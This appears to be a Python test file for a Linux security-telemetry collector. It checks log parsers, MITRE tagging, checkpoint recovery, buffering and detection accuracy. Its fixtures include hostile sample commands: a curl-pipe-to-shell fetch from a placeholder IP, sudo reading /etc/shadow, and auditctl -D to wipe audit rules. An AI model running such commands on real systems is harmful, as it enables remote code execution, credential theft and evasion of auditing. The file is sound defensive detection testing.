"""Unit & integration tests for Group 01 Linux Telemetry subsystem.

Compatible with both stdlib `python -m unittest` and `pytest`.
"""

from __future__ import annotations

import json
from pathlib import Path
import tempfile
import unittest

from linux_telemetry.collector import JsonlSink, LinuxTelemetryCollector, SinkError
from linux_telemetry.detector_preview import evaluate_against_ground_truth
from linux_telemetry.parsers import (
    ParseError,
    parse_auditd_log,
    parse_auth_log,
    parse_firewall_log,
    parse_wazuh_json,
)
from linux_telemetry.schema import sanitize_text
from linux_telemetry.synthetic_generator import generate_dataset


class _ToggleSink:
    def __init__(self) -> None:
        self.online = True
        self.received: list[dict] = []

    def send(self, events: list[dict]) -> None:
        if not self.online:
            raise SinkError("sink offline")
        self.received.extend(events)


class TestLinuxTelemetryParsers(unittest.TestCase):
    def test_auth_ssh_failed_invalid_user(self) -> None:
        line = (
            "2026-12-19T08:15:23Z web-lnx-01 sshd[1234]: "
            "Failed password for invalid user admin from 203.0.113.42 port 55210 ssh2"
        )
        evt = parse_auth_log(line)
        self.assertEqual(evt.log_source, "auth")
        self.assertEqual(evt.event["category"], "authentication")
        self.assertEqual(evt.event["outcome"], "failure")
        self.assertEqual(evt.user["name"], "admin")
        self.assertEqual(evt.network["src_ip"], "203.0.113.42")
        self.assertIn("T1110.001", evt.mitre_hints)
        self.assertIn("invalid_user", evt.tags)

    def test_auth_sudo_suspicious_command(self) -> None:
        line = (
            "2026-12-19T09:00:00Z db-lnx-03 sudo[4455]: "
            "intern : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow"
        )
        evt = parse_auth_log(line)
        self.assertEqual(evt.event["action"], "sudo_exec")
        self.assertGreaterEqual(evt.event["severity_hint"], 8)
        self.assertIn("T1003.008", evt.mitre_hints)

    def test_auth_rfc3164_header_and_sanitization(self) -> None:
        line = "Dec 19 10:11:12 web-lnx-01 sshd[99]: Accepted publickey for rocky\x1b[31m from 10.10.2.8 port 50001 ssh2"
        evt = parse_auth_log(line, default_year=2026)
        self.assertEqual(evt.timestamp, "2026-12-19T10:11:12.000Z")
        self.assertNotIn("\x1b", evt.event["raw_line"])
        self.assertEqual(evt.event["outcome"], "success")

    def test_auditd_hex_proctitle_decode(self) -> None:
        cmd = "curl -s http://192.0.2.50/stage.sh | sh"
        hex_cmd = cmd.encode("utf-8").hex().upper()
        line = f'type=PROCTITLE msg=audit(1766131200.123:1042): node=web-lnx-01 proctitle={hex_cmd} key="suspicious_exec"'
        evt = parse_auditd_log(line)
        self.assertEqual(evt.process["cmdline"], cmd)
        self.assertIn("T1059.004", evt.mitre_hints)
        self.assertIn("T1105", evt.mitre_hints)
        self.assertGreaterEqual(evt.event["severity_hint"], 8)

    def test_auditd_shadow_path_detection(self) -> None:
        line = 'type=PATH msg=audit(1766131200.456:1043): node=db-lnx-03 item=0 name="/etc/shadow" mode=0100640 uid=1002 key="shadow_access"'
        evt = parse_auditd_log(line)
        self.assertEqual(evt.file["path"], "/etc/shadow")
        self.assertEqual(evt.event["category"], "file")
        self.assertIn("T1003.008", evt.mitre_hints)

    def test_firewall_ufw_block_sensitive_port(self) -> None:
        line = (
            "2026-12-19T10:20:30Z web-lnx-01 kernel: [UFW BLOCK] IN=eth0 OUT= "
            "SRC=203.0.113.15 DST=10.10.1.10 LEN=44 PROTO=TCP SPT=49000 DPT=5432"
        )
        evt = parse_firewall_log(line)
        self.assertEqual(evt.event["action"], "firewall_block")
        self.assertEqual(evt.network["dst_port"], 5432)
        self.assertIn("sensitive_port_probe", evt.tags)
        self.assertIn("T1046", evt.mitre_hints)

    def test_wazuh_json_parse_and_malformed_rejection(self) -> None:
        doc = {
            "timestamp": "2026-12-19T11:00:00Z",
            "id": "179000.1",
            "rule": {
                "level": 13,
                "description": "Audit log tampering detected.",
                "id": "100107",
                "groups": ["audit", "tampering"],
                "mitre": {"id": ["T1070.002"]},
            },
            "agent": {"id": "001", "name": "web-lnx-01", "ip": "10.10.1.10"},
            "data": {"dstuser": "intern", "srcip": "203.0.113.15"},
            "full_log": "sudo intern: COMMAND=/usr/sbin/auditctl -D",
        }
        evt = parse_wazuh_json(json.dumps(doc))
        self.assertEqual(evt.log_source, "wazuh")
        self.assertEqual(evt.event["severity_hint"], 9)
        self.assertIn("T1070.002", evt.mitre_hints)

        with self.assertRaises(ParseError):
            parse_wazuh_json("{bad-json")

    def test_deterministic_event_id(self) -> None:
        line = "2026-12-19T08:15:23Z web-lnx-01 sshd[1234]: Failed password for root from 203.0.113.42 port 55210 ssh2"
        e1 = parse_auth_log(line)
        e2 = parse_auth_log(line)
        self.assertEqual(e1.event_id, e2.event_id)

    def test_sanitize_strips_newlines_and_caps_length(self) -> None:
        dirty = "hello\r\nworld\x00\x1b[32m" + ("A" * 2000)
        clean = sanitize_text(dirty, max_len=100)
        self.assertNotIn("\n", clean)
        self.assertNotIn("\x00", clean)
        self.assertNotIn("\x1b", clean)
        self.assertEqual(len(clean), 100)


class TestCollectorResilience(unittest.TestCase):
    def test_restart_recovery_and_deduplication(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            log_file = root / "auth.log"
            lines = [
                f"2026-12-19T08:00:{i:02d}Z web-lnx-01 sshd[100]: Failed password for invalid user user{i} from 203.0.113.10 port {40000 + i} ssh2"
                for i in range(10)
            ]
            # Append one duplicate line verbatim
            lines.append(lines[2])
            log_file.write_text("\n".join(lines) + "\n", encoding="utf-8")

            sink = _ToggleSink()
            c1 = LinuxTelemetryCollector(state_dir=root / "state", sink=sink, batch_size=3)
            batch1 = c1.ingest_file(log_file, source_hint="auth", max_lines=4)
            self.assertEqual(len(batch1), 4)

            # Restart with fresh instance loading persisted checkpoint
            c2 = LinuxTelemetryCollector(state_dir=root / "state", sink=sink, batch_size=3)
            batch2 = c2.ingest_file(log_file, source_hint="auth")
            self.assertEqual(len(batch2), 6)  # 6 unique remaining (1 duplicate skipped)
            self.assertEqual(c2.metrics.duplicates_skipped, 1)
            self.assertEqual(len(sink.received), 10)

            # Re-running again with no new lines emits zero
            self.assertEqual(len(c2.ingest_file(log_file, source_hint="auth")), 0)

    def test_offline_buffer_and_replay(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            log_file = root / "auth.log"
            log_file.write_text(
                "2026-12-19T09:00:01Z web-lnx-01 sshd[1]: Failed password for root from 203.0.113.5 port 44441 ssh2\n"
                "2026-12-19T09:00:02Z web-lnx-01 sshd[1]: Failed password for root from 203.0.113.5 port 44442 ssh2\n",
                encoding="utf-8",
            )
            sink = _ToggleSink()
            sink.online = False
            collector = LinuxTelemetryCollector(state_dir=root / "state", sink=sink, batch_size=10)
            collector.ingest_file(log_file, source_hint="auth")
            self.assertEqual(len(sink.received), 0)
            self.assertEqual(collector.metrics.buffered_count, 2)
            self.assertTrue(collector.buffer_path.exists())

            sink.online = True
            replayed = collector.replay_buffer()
            self.assertEqual(replayed, 2)
            self.assertEqual(len(sink.received), 2)
            self.assertFalse(collector.buffer_path.exists())

    def test_dlq_captures_malformed_lines(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            log_file = root / "bad.log"
            log_file.write_text(
                "COMPLETELY INVALID LINE\n"
                "2026-12-19T09:10:00Z web-lnx-01 sshd[2]: Accepted publickey for alice from 10.10.2.3 port 51000 ssh2\n",
                encoding="utf-8",
            )
            sink = _ToggleSink()
            collector = LinuxTelemetryCollector(state_dir=root / "state", sink=sink)
            collector.ingest_file(log_file, source_hint="auth")
            self.assertEqual(collector.metrics.dlq_count, 1)
            self.assertEqual(len(sink.received), 1)
            self.assertTrue(collector.dlq_path.exists())

    def test_end_to_end_synthetic_generation_and_evaluation(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            summary = generate_dataset(root / "logs", total_events=420, seed=2407)
            self.assertEqual(summary["total_events"], 420)

            out_jsonl = root / "normalized.jsonl"
            collector = LinuxTelemetryCollector(state_dir=root / "state", sink=JsonlSink(out_jsonl))
            collector.ingest_file(root / "logs" / "auth.log", source_hint="auth")
            collector.ingest_file(root / "logs" / "auditd.log", source_hint="auditd")
            collector.ingest_file(root / "logs" / "firewall.log", source_hint="firewall")
            collector.ingest_file(root / "logs" / "wazuh_alerts.jsonl", source_hint="wazuh")

            events = [
                json.loads(ln)
                for ln in out_jsonl.read_text(encoding="utf-8").splitlines()
                if ln.strip()
            ]
            self.assertEqual(len(events), 420)
            self.assertEqual(collector.metrics.dlq_count, 0)

            rules_path = Path(__file__).resolve().parent.parent / "rules" / "linux_detection_rules.json"
            report = evaluate_against_ground_truth(events, root / "logs" / "ground_truth.jsonl", rules_path)
            self.assertEqual(report["total_scored"], 420)
            self.assertGreaterEqual(report["precision"], 0.95)
            self.assertGreaterEqual(report["recall"], 0.95)


if __name__ == "__main__":
    unittest.main()
